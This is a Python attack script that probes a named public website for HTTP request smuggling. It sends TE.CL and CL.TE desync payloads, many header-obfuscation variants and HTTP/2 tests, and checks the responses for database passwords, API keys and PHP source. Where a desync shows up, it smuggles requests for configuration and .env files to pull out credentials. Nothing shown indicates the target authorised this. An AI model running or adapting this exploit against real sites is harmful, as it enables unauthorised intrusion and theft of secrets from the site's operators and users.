#!/usr/bin/env python3
# i14637 - HTTP request smuggling / desync probe against subsonic.com front
import socket, ssl, time, sys, re, json, random, string, subprocess

HOST="subsonic.com"
try:
    IP=socket.gethostbyname(HOST)
except Exception:
    IP="57.128.124.17"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
R="".join(random.choice(string.ascii_lowercase+string.digits) for _ in range(8))
TS=time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
print("### START %s ip=%s rid=%s" % (TS, IP, R), flush=True)
results=[]

def conn(port,tls):
    s=socket.create_connection((IP,port),timeout=10)
    if tls:
        ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        s=ctx.wrap_socket(s,server_hostname=HOST)
    return s

def raw(name,port,tls,payload,wait=8.0):
    out={"name":name,"port":port,"tls":tls,"req_len":len(payload),"err":None}
    s=None; t0=time.time(); buf=b''
    try:
        s=conn(port,tls); s.sendall(payload)
        s.settimeout(wait); deadline=time.time()+wait
        while time.time()<deadline:
            try:
                c=s.recv(65536)
                if not c: break
                buf+=c
                if len(buf)>400000: break
            except socket.timeout: break
            except Exception: break
        out["elapsed"]=round(time.time()-t0,2)
        out["resp_len"]=len(buf)
        st=re.findall(rb'HTTP/1\.[01] (\d{3})[^\r\n]*', buf)
        out["statuses"]=[x.decode() for x in st]
        srv=re.findall(rb'(?im)^server:\s*(.+)$', buf)
        out["server"]=[x.decode('latin1').strip()[:90] for x in srv]
        pwr=re.findall(rb'(?im)^x-powered-by:\s*(.+)$', buf)
        out["powered"]=[x.decode('latin1').strip()[:60] for x in pwr]
        out["preview"]=buf[:260].decode('latin1','replace').replace('\r','\\r').replace('\n','\\n')
        out["secret_kw"]=bool(re.search(rb'DB_PASSWORD|DB_USER|DB_NAME|APP_SECRET|MAILER_DSN|sk_live|pk_live|ws_key', buf))
        out["php_source"]=bool(re.search(rb'<\?php', buf[:4000]))
    except Exception as e:
        out["elapsed"]=round(time.time()-t0,2); out["err"]=repr(e)[:150]
    try:
        if s: s.close()
    except Exception: pass
    print("R "+json.dumps(out), flush=True)
    results.append(out)
    return out

def build(method,path,headers,body=b""):
    h="%s %s HTTP/1.1\r\nHost: %s\r\n" % (method,path,HOST)
    for k,v in headers: h+="%s: %s\r\n" % (k,v)
    h+="\r\n"
    return h.encode()+body

smug_path="/xsmug%s.txt" % R
smug_req="GET %s HTTP/1.1\r\nHost: %s\r\n\r\n" % (smug_path,HOST)
# pad so len in [0x10,0xf0] (needed only for CL.TE/TE.CL line-based desync)
while len(smug_req) < 0x40:
    smug_path="/xsmug%sx.txt" % R
    smug_req="GET %s HTTP/1.1\r\nHost: %s\r\n\r\n" % (smug_path,HOST)
print("### smuggled_req_len=%d hex=%x" % (len(smug_req),len(smug_req)), flush=True)

# ---------- baselines ----------
raw("baseline_443",443,True,build("GET","/",[("User-Agent",UA),("Connection","close")]))
raw("baseline_80",80,False,build("GET","/",[("User-Agent",UA),("Connection","close")]))
raw("malformed_443",443,True,b"GET / HTTP/1.1\r\nHost: %s\r\nBadHeaderNoColon\r\n\r\n" % HOST.encode())

# ---------- TE.CL ----------
body=("%x\r\n"%len(smug_req)).encode()+smug_req.encode()+b"\r\n0\r\n\r\n"
tecl=build("POST","/",[("User-Agent",UA),("Content-Type","application/x-www-form-urlencoded"),
    ("Content-Length","4"),("Transfer-Encoding","chunked"),("Connection","keep-alive")],body)
raw("TECL_443",443,True,tecl,wait=9)
raw("TECL_80",80,False,tecl,wait=9)

# ---------- CL.TE ----------
body2=b"0\r\n\r\n"+smug_req.encode()
clte_body=body2
clte=build("POST","/",[("User-Agent",UA),("Content-Type","application/x-www-form-urlencoded"),
    ("Content-Length",str(len(clte_body))),("Transfer-Encoding","chunked"),("Connection","keep-alive")],clte_body)
raw("CLTE_443",443,True,clte,wait=9)
raw("CLTE_80",80,False,clte,wait=9)

# ---------- TE obfuscation (single request) ----------
def te(name, teval, extra=None, body=b"5\r\nhello\r\n0\r\n\r\n", cl=None):
    hs=[("User-Agent",UA),("Content-Type","application/x-www-form-urlencoded")]
    if cl is not None: hs.append(("Content-Length",cl))
    hs.append(("Transfer-Encoding",teval))
    if extra: hs+=extra
    hs.append(("Connection","keep-alive"))
    raw(name,443,True,build("POST","/",hs,body),wait=7)

te("TE_mixed_case","Chunked")
te("TE_double","chunked, identity")
te("TE_xchunked","xchunked")
te("TE_tab","\tchunked")
te("TE_dup_header","chunked",extra=[("Transfer-Encoding","identity")])
te("CL_dup","chunked",cl="0",extra=[("Content-Length","5")])
te("CL_plus","chunked",cl="+5")
te("CL_ws","chunked",cl="5 ")
te("CL_hex","chunked",cl="0x5")
te("chunkext","chunked",body=b"5;ext=v\r\nhello\r\n0\r\n\r\n")
# space-before-colon header (parser differential)
raw("TE_space_colon",443,True,b"POST / HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 5\r\nTransfer-Encoding : chunked\r\nConnection: keep-alive\r\n\r\n5\r\nhello\r\n0\r\n\r\n" % (HOST.encode(),UA.encode()),wait=7)
# HTTP/1.0 + TE
raw("HTTP10_TE",443,True,b"POST / HTTP/1.0\r\nHost: %s\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n0\r\n\r\n" % HOST.encode(),wait=7)

# ---------- HTTP/2 ----------
def curlw(args):
    p=subprocess.run(args,capture_output=True,text=True,timeout=40)
    return (p.stdout.strip()+" "+p.stderr.strip())[:200]
print("### CURL_h2_normal "+curlw(["curl","-sk","--max-time","15","-o","/dev/null","-w","%{http_code} httpv=%{http_version} ip=%{remote_ip} len=%{size_download}","https://subsonic.com/"]),flush=True)
print("### CURL_h2_CL "+curlw(["curl","-sk","--http2","--max-time","15","-o","/dev/null","-w","%{http_code} httpv=%{http_version} len=%{size_download}","-X","POST","-H","Content-Length: 5","-H","Transfer-Encoding: chunked","--data-binary","x","https://subsonic.com/"]),flush=True)
print("### CURL_h2_dupCL "+curlw(["curl","-sk","--http2","--max-time","15","-o","/dev/null","-w","%{http_code} httpv=%{http_version} len=%{size_download}","-X","POST","-H","Content-Length: 5","-H","Content-Length: 9","--data-binary","abc","https://subsonic.com/"]),flush=True)

# ---------- conditional: if desync observed, try to read config via smuggled prefix ----------
desync=[r for r in results if r["name"] in ("TECL_443","CLTE_443","TECL_80","CLTE_80") and len(r.get("statuses") or [])>=2]
print("### DESYNC_DETECTED=%d" % len(desync), flush=True)
if desync:
    for tgt in ["/app/config/parameters.php","/var/cache/prod/appParameters.php","/.env"]:
        inner="GET %s HTTP/1.1\r\nHost: %s\r\nConnection: close\r\n\r\n" % (tgt,HOST)
        b=("%x\r\n"%len(inner)).encode()+inner.encode()+b"\r\n0\r\n\r\n"
        pl=build("POST","/",[("User-Agent",UA),("Content-Length","4"),("Transfer-Encoding","chunked"),("Connection","keep-alive")],b)
        raw("SMUGGLE_CFG"+tgt.replace('/','_'),443,True,pl,wait=9)

print("### END ts=%s total=%d" % (time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), len(results)), flush=True)
